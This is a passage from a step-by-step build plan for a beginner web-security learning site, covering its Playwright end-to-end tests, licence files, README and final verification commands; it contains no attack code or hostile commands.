  .room-grid { list-style: none; padding: 0; margin: 0; display: grid; gap: 1rem; grid-template-columns: repeat(auto-fill, minmax(min(100%, 240px), 1fr)); }
</style>
```

- [ ] **Step 3: Build and look at it**

Run: `npm run build`
Expected: `3 page(s) built`.

Run: `npm run preview`, open `http://localhost:4321/`.
Expected: hero, then "Client-side tricks" with the Open Redirect card and "Injection" with the XSS card; a solved question from Task 7 shows as `1/4 solved` on its card. Stop the preview server.

- [ ] **Step 4: Checkpoint** (only if the user asked for commits)

```bash
git add src/components/RoomCard.astro src/pages/index.astro && git commit -m "feat: home page with room cards"
```

---

### Task 10: End-to-end tests

**Files:**
- Create: `playwright.config.ts`, `tests/e2e/site.spec.ts`

**Interfaces:**
- Consumes: everything above. Relies on: `.flow` root, counter `"N / 6"` for XSS, button names `Next →`, `form[data-question="stored-name"]`, text `Correct ✓`, `data-testid="room-progress"` text `"1 of 4 questions solved"`.

- [ ] **Step 1: Create `playwright.config.ts`**

```ts
import { defineConfig, devices } from '@playwright/test';

export default defineConfig({
  testDir: 'tests/e2e',
  webServer: {
    command: 'npm run preview',
    url: 'http://localhost:4321/',
    timeout: 120 * 1000,
    reuseExistingServer: !process.env.CI,
  },
  use: { baseURL: 'http://localhost:4321/' },
  projects: [{ name: 'chromium', use: { ...devices['Desktop Chrome'] } }],
});
```

- [ ] **Step 2: Write the tests** — `tests/e2e/site.spec.ts`

Islands hydrate when visible; Astro removes the `ssr` attribute from `<astro-island>` once hydrated, so the tests wait for that before clicking.

```ts
import { expect, test, type Page } from '@playwright/test';

async function hydrated(page: Page, inner: string) {
  const island = page.locator(`astro-island:has(${inner})`).first();
  await island.scrollIntoViewIfNeeded();
  await expect(island).not.toHaveAttribute('ssr');
}

test('home lists both pilot rooms', async ({ page }) => {
  await page.goto('/');
  await expect(page.getByRole('link', { name: /Open Redirect/ })).toBeVisible();
  await expect(page.getByRole('link', { name: /Cross-Site Scripting/ })).toBeVisible();
});

test('XSS room: step through the attack, answer, and keep progress after reload', async ({ page }) => {
  await page.goto('/rooms/xss/');

  await hydrated(page, '.flow');
  const flow = page.locator('.flow').first();
  await expect(flow.getByText('0 / 6')).toBeVisible();
  const next = flow.getByRole('button', { name: 'Next →' });
  for (let i = 0; i < 6; i++) await next.click();
  await expect(flow.getByText('6 / 6')).toBeVisible();
  await expect(next).toBeDisabled();
  await expect(flow.getByText('Step 6:')).toBeVisible();

  const form = 'form[data-question="stored-name"]';
  await hydrated(page, form);
  await page.locator(form).getByRole('textbox').fill('Stored');
  await page.locator(form).getByRole('button', { name: 'Submit' }).click();
  await expect(page.locator(form).getByText('Correct ✓')).toBeVisible();
  await expect(page.getByTestId('room-progress')).toHaveText('1 of 4 questions solved');

  await page.reload();
  await hydrated(page, form);
  await expect(page.locator(form).getByText('Correct ✓')).toBeVisible();
  await expect(page.getByTestId('room-progress')).toHaveText('1 of 4 questions solved');
});

test('a wrong answer is rejected and not saved', async ({ page }) => {
  await page.goto('/rooms/open-redirect/');
  const form = 'form[data-question="location-header"]';
  await hydrated(page, form);
  await page.locator(form).getByRole('textbox').fill('Referer');
  await page.locator(form).getByRole('button', { name: 'Submit' }).click();
  await expect(page.locator(form).getByText('Not quite — try again.')).toBeVisible();
  await expect(page.getByTestId('room-progress')).toHaveText('0 of 4 questions solved');
});

test.describe('phone width', () => {
  test.use({ viewport: { width: 375, height: 812 } });
  for (const path of ['/', '/rooms/open-redirect/', '/rooms/xss/']) {
    test(`no horizontal page scroll on ${path}`, async ({ page }) => {
      await page.goto(path);
      const overflow = await page.evaluate(() => document.documentElement.scrollWidth - window.innerWidth);
      expect(overflow).toBeLessThanOrEqual(0);
    });
  }
});
```

- [ ] **Step 3: Run**

Run: `npm run build && npm run test:e2e`
Expected: 6 passed. If a phone-width test fails, find the wide element with
`document.querySelectorAll('*')` filtered by `el.getBoundingClientRect().right > 375` in the browser console, and fix its CSS (usually a missing `min-width: 0` or `overflow-x: auto`).

- [ ] **Step 4: Checkpoint** (only if the user asked for commits)

```bash
git add playwright.config.ts tests/e2e && git commit -m "test: end-to-end checks for rooms, progress and phone width"
```

---

### Task 11: Open-source files + final verification

**Files:**
- Create: `README.md`, `LICENSE`, `LICENSE-CONTENT`

- [ ] **Step 1: Create `LICENSE`** (MIT, covers code)

```
MIT License

Copyright (c) 2026 The Bug Hunting Rooms contributors

Permission is hereby granted, free of charge, to any person obtaining a copy
of this software and associated documentation files (the "Software"), to deal
in the Software without restriction, including without limitation the rights
to use, copy, modify, merge, publish, distribute, sublicense, and/or sell
copies of the Software, and to permit persons to whom the Software is
furnished to do so, subject to the following conditions:

The above copyright notice and this permission notice shall be included in all
copies or substantial portions of the Software.

THE SOFTWARE IS PROVIDED "AS IS", WITHOUT WARRANTY OF ANY KIND, EXPRESS OR
IMPLIED, INCLUDING BUT NOT LIMITED TO THE WARRANTIES OF MERCHANTABILITY,
FITNESS FOR A PARTICULAR PURPOSE AND NONINFRINGEMENT. IN NO EVENT SHALL THE
AUTHORS OR COPYRIGHT HOLDERS BE LIABLE FOR ANY CLAIM, DAMAGES OR OTHER
LIABILITY, WHETHER IN AN ACTION OF CONTRACT, TORT OR OTHERWISE, ARISING FROM,
OUT OF OR IN CONNECTION WITH THE SOFTWARE OR THE USE OR OTHER DEALINGS IN THE
SOFTWARE.
```

- [ ] **Step 2: Create `LICENSE-CONTENT`** (covers room text)

```
The written course content in src/content/ is licensed under the
Creative Commons Attribution-ShareAlike 4.0 International License (CC BY-SA 4.0).
Full text: https://creativecommons.org/licenses/by-sa/4.0/legalcode

This licence covers only the original text written for this project. It does not
cover "Real-World Bug Hunting" by Peter Yaworski (No Starch Press, 2019), which
the rooms summarise and credit, or the third-party reports they link to.
```

- [ ] **Step 3: Create `README.md`**

````markdown
# Bug Hunting Rooms

Beginner-friendly, interactive rooms that explain web security bugs in plain English.
Each room follows a chapter of *Real-World Bug Hunting: A Field Guide to Web Hacking*
by Peter Yaworski (No Starch Press, 2019) — an independent study guide, not affiliated
with the author or publisher. [Get the book](https://nostarch.com/bughunting/).

## Run it

```sh
npm install
npm run dev        # http://localhost:4321
```

## Checks

```sh
npm run check      # types + content schema
npm test           # unit tests
npm run build && npx playwright install chromium && npm run test:e2e
```

## Add a room

1. Copy `src/content/rooms/07-xss.mdx` to `src/content/rooms/NN-your-slug.mdx`
   (`NN` = book chapter; the URL becomes `/rooms/your-slug/`).
2. Fill in the frontmatter. `questions` must equal the number of `<Question>` boxes.
3. Keep the five tasks: The idea · Watch the attack · Real cases · Spot it / stop it · Check yourself.
4. On every `<Question>`, put `id` and `room` first, then `client:visible`; `room` must equal your slug.
5. Run `npm test` — the content test checks ids, counts and slugs.

### Writing rules

- Write for total beginners: an everyday analogy first, jargon explained on first use.
- Write everything in your own words. Never copy text, figures or code listings from the book.
- Link every real case to its public report in `sources`.
- In MDX prose, put `<`, `>` and `{` inside inline code.

## Deploying under a sub-path

For GitHub Pages project sites, set `site` and `base` in `astro.config.mjs`.
All internal links use `url()` from `src/lib/site.ts`, so they follow `base`.

## Licence

Code: MIT (`LICENSE`). Course text: CC BY-SA 4.0 (`LICENSE-CONTENT`).
````

- [ ] **Step 4: Full verification**

Run: `npm run check`
Expected: `0 errors, 0 warnings`.

Run: `npm test`
Expected: all unit tests pass (progress 5, answers 6, flow 4, content 9 = 24).

Run: `npm run build`
Expected: `3 page(s) built`, no content-layer warnings.

Run: `npm run test:e2e`
Expected: 6 passed.

- [ ] **Step 5: Accessibility score (spec: ≥ 95)**

With `npm run preview` running in another terminal:

Run: `npx --yes lighthouse@13.6.0 http://localhost:4321/ --only-categories=accessibility --chrome-flags="--headless=new" --output=json --output-path=./lh-home.json --quiet`
Run: `npx --yes lighthouse@13.6.0 http://localhost:4321/rooms/xss/ --only-categories=accessibility --chrome-flags="--headless=new" --output=json --output-path=./lh-room.json --quiet`
Run: `node -e "for (const f of ['lh-home.json','lh-room.json']) console.log(f, require('./'+f).categories.accessibility.score*100)"`
Expected: both ≥ 95. If not, read `audits` entries with `score: 0` in the JSON, fix them, and re-run. (`lh-*.json` is git-ignored.)

- [ ] **Step 6: Beginner read-through (spec success criterion)**

Open `/rooms/xss/` in a fresh private window and read it top to bottom as a beginner would. Confirm every question can be answered from the page alone, and every term in **bold** is explained where it first appears. Repeat for `/rooms/open-redirect/`.

- [ ] **Step 7: Checkpoint** (only if the user asked for commits)

```bash
git add README.md LICENSE LICENSE-CONTENT && git commit -m "docs: README and licences"
```

---

## Out of scope for this plan (Phase 2)

Room 0 "Bug Bounty Basics", rooms for chapters 3–6 and 8–18, and the final "Finding Bugs &
Writing Reports" room. Each follows the template above; a separate plan will list them.
